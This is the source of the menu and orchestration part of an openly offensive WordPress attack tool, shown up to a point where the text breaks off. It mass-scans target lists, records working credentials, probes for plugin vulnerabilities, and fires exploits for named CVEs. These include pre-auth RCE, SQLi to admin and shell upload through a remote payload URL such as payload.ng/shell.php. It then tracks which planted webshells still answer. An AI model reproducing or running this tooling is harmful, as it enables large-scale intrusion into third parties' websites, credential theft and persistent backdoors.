package main

import (
	"bufio"
	"context"
	"fmt"
	"io"
	"log"
	"os"
	"os/signal"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

// ---------- tiny ansi kit ----------
const (
	cReset  = "\033[0m"
	cBold   = "\033[1m"
	cDim    = "\033[2m"
	cRed    = "\033[31m"
	cGreen  = "\033[32m"
	cYellow = "\033[33m"
	cBlue   = "\033[34m"
	cCyan   = "\033[36m"
	cWhite  = "\033[97m"
)

var colorOn = isTTY()

func isTTY() bool {
	fi, err := os.Stdout.Stat()
	if err != nil {
		return false
	}
	if os.Getenv("NO_COLOR") != "" {
		return false
	}
	return (fi.Mode() & os.ModeCharDevice) != 0
}

func paint(c, s string) string {
	if !colorOn {
		return s
	}
	return c + s + cReset
}

// ---------- reader ----------
type prompt struct {
	r *bufio.Reader
}

// interruptContext cancels on the first ctrl-c, so a long sweep can be stopped
// cleanly and the output files keep everything found so far.
func interruptContext() (context.Context, func()) {
	ctx, cancel := context.WithCancel(context.Background())
	ch := make(chan os.Signal, 1)
	signal.Notify(ch, os.Interrupt, syscall.SIGTERM)
	go func() {
		select {
		case <-ch:
			fmt.Print("\r" + strings.Repeat(" ", 118) + "\r")
			fmt.Println(paint(cYellow, "  ctrl-c — finishing in-flight checks, saving…"))
			cancel()
		case <-ctx.Done():
		}
		signal.Stop(ch)
	}()
	return ctx, func() { signal.Stop(ch); cancel() }
}

func newPrompt() *prompt { return &prompt{r: bufio.NewReaderSize(os.Stdin, 1<<16)} }

func (p *prompt) ask(label, def string) string {
	if def != "" {
		fmt.Printf("%s %s %s: ", paint(cGreen, "»"), label, paint(cDim, "["+def+"]"))
	} else {
		fmt.Printf("%s %s: ", paint(cGreen, "»"), label)
	}
	line, err := p.r.ReadString('\n')
	if err != nil && line == "" {
		return def
	}
	line = strings.TrimRight(line, "\r\n")
	if line == "" {
		return def
	}
	return line
}

func (p *prompt) askInt(label string, def int) int {
	v := p.ask(label, strconv.Itoa(def))
	n, err := strconv.Atoi(strings.TrimSpace(v))
	if err != nil {
		return def
	}
	return n
}

// askBlock reads lines until a blank line (or "END").
func (p *prompt) askBlock(label string) []string {
	fmt.Printf("%s %s %s\n", paint(cGreen, "»"), label, paint(cDim, "(blank line = done, or give a file path)"))
	var out []string
	for {
		fmt.Print(paint(cDim, "  | "))
		line, err := p.r.ReadString('\n')
		line = strings.TrimRight(line, "\r\n")
		if line == "" && err != nil {
			break
		}
		if strings.TrimSpace(line) == "" {
			break
		}
		out = append(out, strings.TrimSpace(line))
	}
	return out
}

func (p *prompt) pause() {
	fmt.Print(paint(cDim, "\n  press enter to go back"))
	p.r.ReadString('\n')
}

// ---------- banner ----------
func banner() {
	green := func(s string) string { return paint(cGreen, s) }
	dim := func(s string) string { return paint(cDim, s) }
	fmt.Print("\n")
	fmt.Println(green("  ██╗    ██╗██████╗       ██████╗ ██████╗ ██████╗  █████╗     ██████╗ ██████╗ ██████╗  █████╗ "))
	fmt.Println(green("  ██║    ██║██╔══██╗     ██╔════╝██╔═══██╗██╔══██╗██╔══██╗    ██╔════╝██╔═══██╗██╔══██╗██╔══██╗"))
	fmt.Println(green("  ██║ █╗ ██║██████╔╝     ██║     ██║   ██║██████╔╝███████║    ██║     ██║   ██║██████╔╝███████║"))
	fmt.Println(green("  ██║███╗██║██╔═══╝      ██║     ██║   ██║██╔══██╗██╔══██║    ██║     ██║   ██║██╔══██╗██╔══██║"))
	fmt.Println(green("  ╚███╔███╔╝██║          ╚██████╗╚██████╔╝██████╔╝██║  ██║    ╚██████╗╚██████╔╝██████╔╝██║  ██║"))
	fmt.Println(green("   ╚══╝╚══╝ ╚═╝           ╚═════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝     ╚═════╝ ╚═════╝ ╚═════╝ ╚═╝  ╚═╝"))
	fmt.Println(dim("   ─────────────────────────────────────────────────────────────────────────────────────────"))
	fmt.Printf("   %s %s   %s\n", paint(cBold+cWhite, "wp checker + exploit suite"), paint(cCyan, "by luciaa0x7 :3"),
		paint(cDim, "build "+BuildTag))
	fmt.Println(dim("   ─────────────────────────────────────────────────────────────────────────────────────────"))
	fmt.Print("\n")
}

func menuItems() [][2]string {
	return [][2]string{
		{"1", "mass check        — list file / paste block, full scan"},
		{"2", "single target     — one url, optional user:pass"},
		{"3", "vuln scan         — plugin/CVE probes only, no exploit"},
		{"4", "exploit → tatsu   — CVE-2021-25094 pre-auth RCE"},
		{"5", "exploit → wpa     — CVE-2024-27956 SQLi → admin"},
		{"6", "exploit → ccx     — Negat1ve shell backdoor"},
		{"7", "exploit → breeze  — gravatar sideload"},
		{"8", "exploit → supsys  — CVE-2026-4257 SSTI"},
		{"9", "shell upload      — needs working admin creds"},
		{"10", "exploit + check  — check list then fire on hits"},
		{"11", "shells only      — list taken shells, verify which still answer"},
		{"12", "cve-2026-1830    — quick playground upload"},
		{"13", "cve-2026-1405    — slider future upload"},
		{"14", "cve-2025-7441    — storychief webhook"},
		{"15", "cve-2026-85097   — bricksforge form submit"},
		{"16", "cve-2026-143966  — nik voice ticketing"},
		{"17", "find lists       — scan for .txt target lists, pick one"},
		{"18", "auth upload      — login with found creds → plugin shell, whole list"},
		{"0", "exit"},
	}
}

func showMenu() {
	items := menuItems()
	fmt.Println(paint(cCyan, "  ┌── menu ────────────────────────────────────────────────────┐"))
	for _, it := range items[:len(items)-1] {
		fmt.Printf("  │ %s  %s\n", paint(cGreen+cBold, fmt.Sprintf("%2s", it[0])), it[1])
	}
	fmt.Printf("  │ %s  %s\n", paint(cRed+cBold, fmt.Sprintf("%2s", "0")), items[len(items)-1][1])
	fmt.Println(paint(cCyan, "  └────────────────────────────────────────────────────────────┘"))
}

// ---------- run loop ----------
func RunMenu() {
	// net/http logs noisy idle-connection junk straight through the std logger
	// ("Unsolicited response received on idle HTTP channel ..."), which shreds
	// the progress bar. the menu speaks for itself, so the std logger is off.
	log.SetOutput(io.Discard)

	p := newPrompt()
	reader := p.r

	for {
		if reader.Buffered() == 0 {
			banner()
			showMenu()
		}
		fmt.Print("\n" + paint(cGreen+cBold, "  ❯ ") + paint(cWhite, "choose") + paint(cDim, " (0-18)") + ": ")
		choice, err := reader.ReadString('\n')
		choice = strings.TrimSpace(choice)
		if err != nil && choice == "" {
			fmt.Println(paint(cDim, "\n  bye :3"))
			return
		}

		switch choice {
		case "1":
			menuMassCheck(p)
		case "2":
			menuSingle(p)
		case "3":
			menuVulnScan(p)
		case "4", "5", "6", "7", "8":
			menuExploit(p, choice)
		case "9":
			menuShellUpload(p)
		case "10":
			menuCheckThenExploit(p)
		case "11":
			menuShells(p)
		case "12", "13", "14", "15", "16":
			menuExploit(p, choice)
		case "17":
			if path := menuFindLists(p); path != "" {
				lastList = path
			}
		case "18":
			menuAuthUpload(p)
		case "0", "q", "exit":
			fmt.Println(paint(cDim, "\n  bye :3"))
			return
		default:
			fmt.Println(paint(cRed, "  ✖ not a number in the menu"))
		}
		p.pause()
	}
}

// ---------- shared: gather targets ----------
// lastList is whatever menu 17 or the last file prompt picked, so a long run
// can be restarted without retyping (or repasting) the path.
var lastList string

func gatherTargets(p *prompt) []string {
	hint := ""
	if lastList != "" {
		hint = lastList
	}
	first := p.ask("list file path, or just paste the first target", hint)
	if first == "" {
		return nil
	}
	if _, err := os.Stat(first); err == nil {
		lastList = first
		return readTargets(first, "")
	}
	// inline paste: one target, then opt-in for more (never swallow the next answers)
	out := []string{first}
	if strings.ToLower(p.ask("add more targets? y/n", "n")) == "y" {
		out = append(out, p.askBlock("keep pasting targets")...)
	}
	return out
}

// ---------- live progress bar ----------
type progress struct {
	mu                  sync.Mutex
	total, done         int
	works, vuln, shells int
	skip, errs          int
	start               time.Time
	bar                 bool
}

func newProgress(total int, bar bool) *progress {
	return &progress{total: total, start: time.Now(), bar: bar}
}

func fmtDuration(d time.Duration) string {
	if d < time.Minute {
		return fmt.Sprintf("%ds", int(d.Seconds()))
	}
	if d < time.Hour {
		return fmt.Sprintf("%dm%02ds", int(d.Minutes()), int(d.Seconds())%60)
	}
	return fmt.Sprintf("%dh%02dm", int(d.Hours()), int(d.Minutes())%60)
}

func (p *progress) render() string {
	if p.total == 0 {
		return ""
	}
	frac := float64(p.done) / float64(p.total)
	width := 24
	filled := int(frac * float64(width))
	if filled > width {
		filled = width
	}
	barStr := strings.Repeat("█", filled) + strings.Repeat("░", width-filled)

	el := time.Since(p.start).Seconds()
	rate := 0.0
	if el > 0 {
		rate = float64(p.done) / el
	}
	eta := "--"
	if rate > 0 && p.done < p.total {
		eta = fmtDuration(time.Duration(float64(p.total-p.done)/rate) * time.Second)
	}
	return fmt.Sprintf("%s %s %s/%s  %s  eta %s  %s %d  %s %d",
		paint(cGreen, barStr),
		paint(cBold+cWhite, fmt.Sprintf("%3d%%", int(frac*100))),
		fmt.Sprintf("%d", p.done), fmt.Sprintf("%d", p.total),
		paint(cCyan, fmt.Sprintf("%.1f/s", rate)),
		eta,
		paint(cGreen, "works"), p.works,
		paint(cYellow, "vuln"), p.vuln)
}

func (p *progress) clearLine() {
	if p.bar {
		fmt.Print("\r" + strings.Repeat(" ", 118) + "\r")
	}
}

func (p *progress) redraw() {
	if p.bar {
		fmt.Print("\r" + p.render())
	}
}

// hitRow prints a row above the live bar (mutex held by caller or self)
func (p *progress) hitRow(r CheckResult) {
	p.mu.Lock()
	defer p.mu.Unlock()
	if p.bar {
		p.clearLine()
		printRow(r)
		p.redraw()
		return
	}
	printRow(r)
}

func (p *progress) bump(r CheckResult) {
	p.mu.Lock()
	p.done++
	switch {
	case r.Status == "shell_uploaded":
		p.shells++
	case r.Status == "cve_vulnerable":
		p.vuln++
	case r.Status == "success" || r.Status == "woocommerce" || r.Status == "wp_file_manager" ||
		r.Status == "plugin_install" || r.Status == "theme_editor" || r.Status == "add_page" || r.Status == "add_post":
		p.works++
	case r.Status == "failed" || r.Status == "invalid":
		p.skip++
	default:
		p.errs++
	}
	p.mu.Unlock()
}

func (p *progress) startTicker(stop chan struct{}) {
	if !p.bar {
		return
	}
	go func() {
		t := time.NewTicker(200 * time.Millisecond)
		defer t.Stop()
		for {
			select {
			case <-stop:
				p.mu.Lock()
				p.clearLine()
				p.mu.Unlock()
				return
			case <-t.C:
				p.mu.Lock()
				p.redraw()
				p.mu.Unlock()
			}
		}
	}()
}

func isGoodStatus(st string) bool {
	switch st {
	case "success", "woocommerce", "wp_file_manager", "plugin_install", "theme_editor", "add_page", "add_post":
		return true
	}
	return false
}

func isInteresting(r CheckResult) bool {
	return r.Status == "shell_uploaded" || r.Status == "cve_vulnerable" || isGoodStatus(r.Status)
}

// ---------- streaming batch runner ----------
type batchResult struct {
	Stats   checkStats
	Done    int
	Elapsed time.Duration
	Aborted bool
}

type checkStats struct {
	works, vuln, shells, failed, errors int
}

// runBatch streams every check through onResult as it lands. A fixed worker
// pool means a 150k list costs `conc` goroutines, not 150k, and ctrl-c stops it
// the moment the signal lands.
func runBatch(ctx context.Context, targets []string, conc int, opt CheckOptions,
	onResult func(CheckResult), bar bool) batchResult {

	if conc < 1 {
		conc = 1
	}
	if conc > len(targets) && len(targets) > 0 {
		conc = len(targets)
	}

	prog := newProgress(len(targets), bar)
	stop := make(chan struct{})
	prog.startTicker(stop)

	jobs := make(chan string)
	var wg sync.WaitGroup

	for i := 0; i < conc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for t := range jobs {
				if ctx.Err() != nil {
					continue // drain, do not count as an error
				}
				r := CheckOne(ctx, t, opt)
				if ctx.Err() != nil && r.Status == "error" {
					continue
				}
				prog.bump(r)
				if onResult != nil {
					if isInteresting(r) {
						prog.hitRow(r)
					}
					onResult(r)
				}
			}
		}()
	}

feed:
	for _, t := range targets {
		select {
		case <-ctx.Done():
			break feed
		case jobs <- t:
		}
	}
	close(jobs)
	wg.Wait()
	close(stop)
	time.Sleep(250 * time.Millisecond)

	prog.mu.Lock()
	st := checkStats{works: prog.works, vuln: prog.vuln, shells: prog.shells,
		failed: prog.skip, errors: prog.errs}
	done := prog.done
	prog.mu.Unlock()
	return batchResult{Stats: st, Done: done, Elapsed: time.Since(prog.start),
		Aborted: done < len(targets)}
}

// ---------- streaming output files ----------
// Everything is opened in append mode. A five hour run that gets interrupted,
// restarted, or hit by a second menu session must never truncate what it already
// found, so nothing here ever calls os.Create.
type outFiles struct {
	mu                   sync.Mutex
	works, vuln, checked *os.File
	bw, bv, bc           *bufio.Writer
	nw, nv               int
	seenW, seenV, seenC  map[string]bool
}

func appendFile(path string) *os.File {
	f, err := os.OpenFile(path, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0o644)
	if err != nil {
		return nil
	}
	return f
}

func scanLines(path string, fn func(string)) {
	f, err := os.Open(path)
	if err != nil {
		return
	}
	defer f.Close()
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 0, 64*1024), 1<<20)
	for sc.Scan() {
		fn(sc.Text())
	}
}

func loadChecked() map[string]bool {
	seen := map[string]bool{}
	scanLines(filepath.Join(outDir(), "checked.txt"), func(l string) {
		seen[strings.TrimSpace(l)] = true
	})
	return seen
}

func openOut() *outFiles {
	d := outDir()
	o := &outFiles{seenW: map[string]bool{}, seenV: map[string]bool{}, seenC: map[string]bool{}}

	// remember what earlier runs already wrote so nothing is duplicated
	scanLines(filepath.Join(d, "works.txt"), func(l string) { o.seenW[l] = true })
	scanLines(filepath.Join(d, "vuln.txt"), func(l string) { o.seenV[l] = true })

	if o.works = appendFile(filepath.Join(d, "works.txt")); o.works != nil {
		o.bw = bufio.NewWriter(o.works)
	}
	if o.vuln = appendFile(filepath.Join(d, "vuln.txt")); o.vuln != nil {
		o.bv = bufio.NewWriter(o.vuln)
	}
	if o.checked = appendFile(filepath.Join(d, "checked.txt")); o.checked != nil {
		o.bc = bufio.NewWriter(o.checked)
	}
	return o
}

func (o *outFiles) record(r CheckResult) {
	// every worker calls this at once: the dedupe maps and the writers are shared
	o.mu.Lock()
	defer o.mu.Unlock()
	target := r.Target
	if target == "" {
		target = r.URL
	}
	if o.bc != nil && target != "" && !o.seenC[target] {
		o.seenC[target] = true
		fmt.Fprintln(o.bc, target)
	}
	if isGoodStatus(r.Status) && r.Username != "" && o.bw != nil {
		line := fmt.Sprintf("%s#%s@%s", r.URL, r.Username, r.Password)
		if !o.seenW[line] {
			o.seenW[line] = true
			fmt.Fprintln(o.bw, line)
			o.nw++
		}
	}
	if o.bv != nil {
		for _, c := range r.CVEs {
			if c.Status != "vulnerable" {
				continue
			}
			line := fmt.Sprintf("%s\t%s\t%s", r.URL, c.CVE, c.Plugin)
			if !o.seenV[line] {
				o.seenV[line] = true
				fmt.Fprintln(o.bv, line)
				o.nv++
			}
		}
		if r.ShellURL != "" {
			line := r.ShellURL + "\tSHELL"
			if !o.seenV[line] {
				o.seenV[line] = true
				fmt.Fprintln(o.bv, line)
				o.nv++
			}
		}
	}
}

func (o *outFiles) flush() {
	o.mu.Lock()
	defer o.mu.Unlock()
	if o.bw != nil {
		o.bw.Flush()
	}
	if o.bv != nil {
		o.bv.Flush()
	}
	if o.bc != nil {
		o.bc.Flush()
	}
}

func (o *outFiles) close() {
	o.flush()
	d := outDir()
	o.mu.Lock()
	nw, nv := o.nw, o.nv
	o.mu.Unlock()
	fmt.Printf("  %s new this run: works %d, vuln %d\n", paint(cDim, "saved →"), nw, nv)
	fmt.Printf("  %s %s/works.txt   %s/vuln.txt   %s/checked.txt\n", paint(cDim, "files →"), d, d, d)
}

// ---------- row + summary printers ----------
func printRow(r CheckResult) {
	var tag, color string
	switch {
	case r.Status == "shell_uploaded":
		tag, color = "SHELL", cWhite
	case r.Status == "cve_vulnerable":
		tag, color = "VULN ", cYellow
	case isGoodStatus(r.Status):
		tag, color = "WORKS", cGreen
	case r.Status == "failed" || r.Status == "invalid":
		tag, color = "SKIP ", cRed
	default:
		tag, color = "ERR  ", cDim
	}
	url := r.URL
	if url == "" {
		url = r.Target
	}
	if len(url) > 46 {
		url = url[:46]
	}
	extra := ""
	if r.Username != "" && isGoodStatus(r.Status) {
		extra = paint(cCyan, r.Username+":"+r.Password)
	}
	if r.Status == "cve_vulnerable" {
		names := []string{}
		for _, c := range r.CVEs {
			if c.Status == "vulnerable" {
				names = append(names, c.CVE)
			}
		}
		extra = paint(cYellow, strings.Join(names, ", "))
	}
	if r.ShellURL != "" {
		extra = paint(cWhite, r.ShellURL)
	}
	if r.Error != "" && (tag == "ERR  " || tag == "SKIP ") {
		extra = paint(cDim, truncate(r.Error, 46))
	}
	fmt.Printf("  %s  %-46s %s\n", paint(color, "["+tag+"]"), url, extra)
}

func summary(st checkStats, n int, el time.Duration) {
	rate := 0.0
	if el.Seconds() > 0 {
		rate = float64(n) / el.Seconds()
	}
	fmt.Printf("\n  %s %d checked in %s  %s %s\n",
		paint(cBold+cWhite, "done:"), n, el.Round(time.Millisecond),
		paint(cDim, "→"), paint(cGreen, fmt.Sprintf("%.1f checks/s", rate)))
	fmt.Printf("  %s %d   %s %d   %s %d   %s %d   %s %d\n",
		paint(cGreen, "works"), st.works,
		paint(cYellow, "vuln"), st.vuln,
		paint(cWhite, "shells"), st.shells,
		paint(cRed, "skip"), st.failed,
		paint(cDim, "err"), st.errors)
}

// ---------- target filtering / resume ----------
func isLocalTarget(t string) bool {
	l := strings.ToLower(t)
	return strings.Contains(l, "127.0.0.1") || strings.Contains(l, "localhost") ||
		strings.Contains(l, "://[::1]") || strings.Contains(l, "192.168.") || strings.Contains(l, "10.0.0.")
}

func resumeFilter(p *prompt, targets []string) []string {
	seen := loadChecked()
	if len(seen) == 0 {
		return targets
	}
	skip := 0
	for _, t := range targets {
		k := t
		if f := strings.Fields(t); len(f) > 0 {
			k = f[0]
		}
		if !isLocalTarget(t) && (seen[k] || seen[t]) {
			skip++
		}
	}
	if skip == 0 {
		return targets
	}
	if strings.ToLower(p.ask(fmt.Sprintf("resume: %d of %d already checked, skip them? y/n", skip, len(targets)), "y")) == "n" {
		return targets
	}
	out := make([]string, 0, len(targets)-skip)
	for _, t := range targets {
		k := t
		if f := strings.Fields(t); len(f) > 0 {
			k = f[0]
		}
		if !isLocalTarget(t) && (seen[k] || seen[t]) {
			continue
		}
		out = append(out, t)
	}
	fmt.Printf("  %s %d targets left\n", paint(cDim, "→"), len(out))
	return out
}

// ---------- menu 1: mass check ----------
func menuMassCheck(p *prompt) {
	fmt.Printf("\n%s\n", paint(cCyan+cBold, "  [1] MASS CHECK"))
	targets := gatherTargets(p)
	if len(targets) == 0 {
		fmt.Println(paint(cRed, "  no targets"))
		return
	}
	conc := p.askInt("concurrency", 100)
	to := p.askInt("timeout seconds", 8)
	cves := strings.ToLower(p.ask("scan CVEs? y/n", "y")) != "n"
	targets = resumeFilter(p, targets)
	if len(targets) == 0 {
		fmt.Println(paint(cGreen, "  everything in that list was already checked"))
		return
	}

	fmt.Printf("\n  %s %d targets @ %d threads  %s\n\n", paint(cDim, "→ running"), len(targets), conc,
		paint(cDim, "(ctrl-c stops and keeps what it found)"))

	files := openOut()
	ctx, stop := interruptContext()
	defer stop()

	res := runBatch(ctx, targets, conc,
		CheckOptions{Timeout: time.Duration(to) * time.Second, CheckPlugins: true, CheckCVEs: cves},
		func(r CheckResult) { files.record(r); files.flush() }, colorOn)

	files.close()
	summary(res.Stats, res.Done, res.Elapsed)
	if res.Aborted {
		fmt.Println(paint(cYellow, "  stopped early — rerun the same list to resume where it stopped"))
	}
}

// ---------- menu 2: single ----------
func menuSingle(p *prompt) {
	fmt.Printf("\n%s\n", paint(cCyan+cBold, "  [2] SINGLE TARGET"))
	t := p.ask("target (url#user@pass or just url)", "")
	if t == "" {
		return
	}
	to := p.askInt("timeout seconds", 10)
	r := CheckOne(context.Background(), t, CheckOptions{Timeout: time.Duration(to) * time.Second, CheckPlugins: true, CheckCVEs: true})
	printRow(r)
	if r.WPVersion != "" {
		fmt.Printf("  %s %s\n", paint(cDim, "wordpress"), r.WPVersion)
	}
	if r.WAF != "" {
		fmt.Printf("  %s %s\n", paint(cDim, "waf"), r.WAF)
	}
	if len(r.Capabilities) > 0 {
		fmt.Printf("  %s %s\n", paint(cDim, "caps"), strings.Join(r.Capabilities, ", "))
	}
	if len(r.PluginsDetected) > 0 {
		fmt.Printf("  %s %s\n", paint(cDim, "plugins"), strings.Join(r.PluginsDetected, ", "))
	}
	for _, c := range r.CVEs {
		if c.Status == "vulnerable" {
			v := VulnerablePlugins[c.Plugin]
			maxV := ""
			if v != nil && v.MaxVulnerable != "" {
				maxV = " (<= " + v.MaxVulnerable + ")"
			}
			fmt.Printf("  %s %s %s%s\n", paint(cYellow, "vuln"), c.CVE, c.Name, maxV)
		}
	}
	fmt.Printf("  %s %dms\n", paint(cDim, "took"), r.ResponseTime)
}

// ---------- menu 3: vuln scan only ----------
func menuVulnScan(p *prompt) {
	fmt.Printf("\n%s\n", paint(cCyan+cBold, "  [3] VULN SCAN (no exploit)"))
	targets := gatherTargets(p)
	if len(targets) == 0 {
		return
	}
	conc := p.askInt("concurrency", 50)
	targets = resumeFilter(p, targets)
	if len(targets) == 0 {
		fmt.Println(paint(cGreen, "  everything in that list was already checked"))
		return
	}
	fmt.Println()
	hits := 0
	var mu sync.Mutex
	files := openOut()
	ctx, stop := interruptContext()
	defer stop()

	res := runBatch(ctx, targets, conc,
		CheckOptions{Timeout: 8 * time.Second, CheckPlugins: true, CheckCVEs: true},
		func(r CheckResult) {
			if r.Status == "cve_vulnerable" {
				mu.Lock()
				hits++
				mu.Unlock()
				files.record(r)
				files.flush()
			}
		}, colorOn)

	files.close()
	summary(res.Stats, res.Done, res.Elapsed)
}

// ---------- menu 4-8: exploits ----------
func menuExploit(p *prompt, choice string) {
	mods := map[string]string{
		"4": "tatsu", "5": "wp_automatic", "6": "ccx", "7": "breeze", "8": "contact_form_supsystic",
		"12": "quick_playground", "13": "slider_future", "14": "storychief",
		"15": "bricksforge", "16": "nikvotia",
	}
	mod := mods[choice]
	info := VulnerablePlugins[mod]
	title := mod
	if info != nil {
		title = fmt.Sprintf("%s  %s", info.Name, info.CVE)
	}
	fmt.Printf("\n%s %s\n", paint(cCyan+cBold, "  ["+choice+"] EXPLOIT →"), paint(cWhite, title))

	targets := gatherTargets(p)
	if len(targets) == 0 {
		return
	}
	conc := p.askInt("concurrency", 10)
	cmd := "id"
	payload := "http://payload.ng/shell.php"
	page := ""
	switch mod {
	case "tatsu", "contact_form_supsystic", "quick_playground", "slider_future",
		"storychief", "bricksforge", "nikvotia":
		cmd = p.ask("command to run", "id")
	}
	if mod == "contact_form_supsystic" {
		page = p.ask("form page url (page rendering the supsystic form)", "")
	}
	if mod == "breeze" {
		payload = p.ask("payload url", "http://payload.ng/shell.php")
	}
	if mod == "slider_future" {
		// empty = the built-in data: URI shell, so no hosting is needed
		payload = p.ask("payload url (empty = built-in shell)", "")
	}

	fmt.Println()
	sem := make(chan struct{}, conc)
	var wg sync.WaitGroup
	var mu sync.Mutex
	ok := 0
	files := openOut()
	for _, t := range targets {
		wg.Add(1)
		go func(t string) {
			defer wg.Done()
			sem <- struct{}{}
			defer func() { <-sem }()
			base := baseURL(t)
			ctx := context.Background()
			to := 25 * time.Second
			var res ExploitResult
			switch mod {
			case "tatsu":
				res = ExploitTatsu(ctx, base, cmd, to)
			case "wp_automatic":
				res = ExploitWPAutomatic(ctx, base, "", "", to)
			case "ccx":
				res = ExploitCCX(ctx, base, to)
			case "breeze":
				res = ExploitBreeze(ctx, base, payload, to)
			case "contact_form_supsystic":
				p2 := page
				if p2 == "" {
					p2 = base + "/"
				}
				res = ExploitSupsystic(ctx, p2, cmd, to)
			case "quick_playground":
				res = ExploitQuickPlayground(ctx, base, cmd, to)
			case "slider_future":
				res = ExploitSliderFuture(ctx, base, payload, cmd, to)
			case "storychief":
				res = ExploitStoryChief(ctx, base, cmd, to)
			case "bricksforge":
				res = ExploitBricksforge(ctx, base, cmd, to)
			case "nikvotia":
				res = ExploitNikVoice(ctx, base, cmd, to)
			}
			mu.Lock()
			defer mu.Unlock()
			if res.Success {
				ok++
				fmt.Printf("  %s %-40s %s\n", paint(cGreen, "[+] SHELL"), truncate(base, 40), paint(cCyan, res.ShellURL))
				if res.Output != "" {
					fmt.Printf("      %s\n", paint(cDim, truncate(strings.ReplaceAll(res.Output, "\n", " "), 100)))
				}
				files.record(CheckResult{URL: base, Target: base, Status: "shell_uploaded",
					ShellURL: res.ShellURL, Username: res.CredsUser, Password: res.CredsPass})
				files.flush()
			} else {
				fmt.Printf("  %s %-40s %s\n", paint(cRed, "[-] fail "), truncate(base, 40), paint(cDim, truncate(res.Error, 60)))
			}
		}(t)
	}
	wg.Wait()
	files.close()
	fmt.Printf("\n  %s %d/%d got a shell\n", paint(cBold+cWhite, "done:"), ok, len(targets))
}

// ---------- menu 9: shell upload ----------
func menuShellUpload(p *prompt) {
	fmt.Printf("\n%s\n", paint(cCyan+cBold, "  [9] SHELL UPLOAD (needs admin creds)"))
	t := p.ask("target url", "")
	creds := p.ask("user:pass", "")
	if t == "" || creds == "" {
		return
	}
	u, pw, _ := strings.Cut(creds, ":")
	base := baseURL(t)
	s := nextSession()
	if !WPLogin(context.Background(), s, base, u, pw, 25*time.Second) {
		fmt.Println(paint(cRed, "  ✖ login failed"))
		return
	}
	fmt.Println(paint(cGreen, "  ✓ logged in"))
	res := UploadShellViaPlugin(context.Background(), s, base, 25*time.Second)
	if res.Success {
		fmt.Printf("  %s %s\n", paint(cGreen, "[+] SHELL"), paint(cCyan, res.ShellURL))
	} else {
		fmt.Printf("  %s %s\n", paint(cRed, "[-] fail "), res.Error)
	}
}

// ---------- menu 10: check then exploit ----------
func menuCheckThenExploit(p *prompt) {
	fmt.Printf("\n%s\n", paint(cCyan+cBold, "  [10] CHECK LIST → FIRE ON HITS"))
	targets := gatherTargets(p)
	if len(targets) == 0 {
		return
	}
	conc := p.askInt("concurrency", 100)
	targets = resumeFilter(p, targets)
	if len(targets) == 0 {
		fmt.Println(paint(cGreen, "  everything in that list was already checked"))
		return
	}
	fmt.Printf("\n  %s %d targets @ %d threads  %s\n\n", paint(cDim, "→ running"), len(targets), conc,
		paint(cDim, "(ctrl-c stops and keeps what it found)"))

	files := openOut()
	byMod := map[string][]string{}
	var mu2 sync.Mutex
	ctx, stop := interruptContext()
	defer stop()

	res := runBatch(ctx, targets, conc,
		CheckOptions{Timeout: 8 * time.Second, CheckPlugins: true, CheckCVEs: true},
		func(r CheckResult) {
			files.record(r)
			files.flush()
			if r.Status != "cve_vulnerable" {
				return
			}
			mu2.Lock()
			for _, c := range r.CVEs {
				if c.Status == "vulnerable" {
					byMod[c.Plugin] = append(byMod[c.Plugin], r.URL)
				}
			}
			mu2.Unlock()
		}, colorOn)

	files.close()
	summary(res.Stats, res.Done, res.Elapsed)
	if res.Aborted {
		fmt.Println(paint(cYellow, "  stopped early — rerun the same list to resume"))
	}

	if len(byMod) == 0 {
		fmt.Println(paint(cDim, "\n  nothing exploitable in that list"))
		return
	}
	fmt.Println()
	keys := sortedKeys(byMod)
	for i, k := range keys {
		info := VulnerablePlugins[k]
		name, cve := k, ""
		if info != nil {
			name, cve = info.Name, info.CVE
		}
		fmt.Printf("  %s  %-28s %s  %s\n", paint(cGreen+cBold, fmt.Sprintf("%d)", i+1)),
			name, paint(cDim, cve), paint(cWhite, fmt.Sprintf("%d target(s)", len(byMod[k]))))
	}
	pick := p.askInt("fire which one? (0 = none)", 0)
	if pick < 1 || pick > len(keys) {
		return
	}
	mod := keys[pick-1]
	cmd := "id"
	switch mod {
	case "tatsu", "contact_form_supsystic", "quick_playground", "slider_future",
		"storychief", "bricksforge", "nikvotia":
		cmd = p.ask("command to run", "id")
	}
	page := ""
	if mod == "contact_form_supsystic" {
		page = p.ask("form page url", "")
	}
	fmt.Println()
	out := openOut()
	for _, t := range byMod[mod] {
		base := baseURL(t)
		ctx := context.Background()
		var r ExploitResult
		switch mod {
		case "tatsu":
			r = ExploitTatsu(ctx, base, cmd, 25*time.Second)
		case "wp_automatic":
			r = ExploitWPAutomatic(ctx, base, "", "", 25*time.Second)
		case "ccx":
			r = ExploitCCX(ctx, base, 25*time.Second)
		case "breeze":
			r = ExploitBreeze(ctx, base, "http://payload.ng/shell.php", 25*time.Second)
		case "contact_form_supsystic":
			pg := page
			if pg == "" {
				pg = base + "/"
			}
			r = ExploitSupsystic(ctx, pg, cmd, 25*time.Second)
		}
		if r.Success {
			fmt.Printf("  %s %-40s %s\n", paint(cGreen, "[+] SHELL"), truncate(base, 40), paint(cCyan, r.ShellURL))
			out.record(CheckResult{URL: base, Target: base, Status: "shell_uploaded", ShellURL: r.ShellURL})
			out.flush()
		} else {
			fmt.Printf("  %s %-40s %s\n", paint(cRed, "[-] fail "), truncate(base, 40), paint(cDim, truncate(r.Error, 60)))
		}
	}
	out.close()
}

// outDir keeps results next to the project no matter where the binary is
// launched from (a shell sitting in another folder would scatter out/ dirs).
func outDir() string {
	if v := os.Getenv("WPCOBA_OUT"); v != "" {
		os.MkdirAll(v, 0o755)
		return v
	}
	if exe, err := os.Executable(); err == nil {
		if r, err := filepath.EvalSymlinks(exe); err == nil {
			exe = r
		}
		root := filepath.Dir(filepath.Dir(exe)) // <root>/bin/wp-cobacoba
		if _, err := os.Stat(filepath.Join(root, "engine")); err == nil {
			d := filepath.Join(root, "out")
			os.MkdirAll(d, 0o755)
			return d
		}
	}
	os.MkdirAll("out", 0o755)
	return "out"
}

// ---------- menu 11: shells only ----------
type shellRow struct {
	URL   string
	Alive bool
	Info  string
}

func probeShell(url string) shellRow {
	s := NewSession(0)
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Second)
	defer cancel()
	r, err := s.Get(ctx, url, 8*time.Second)
	if err != nil {
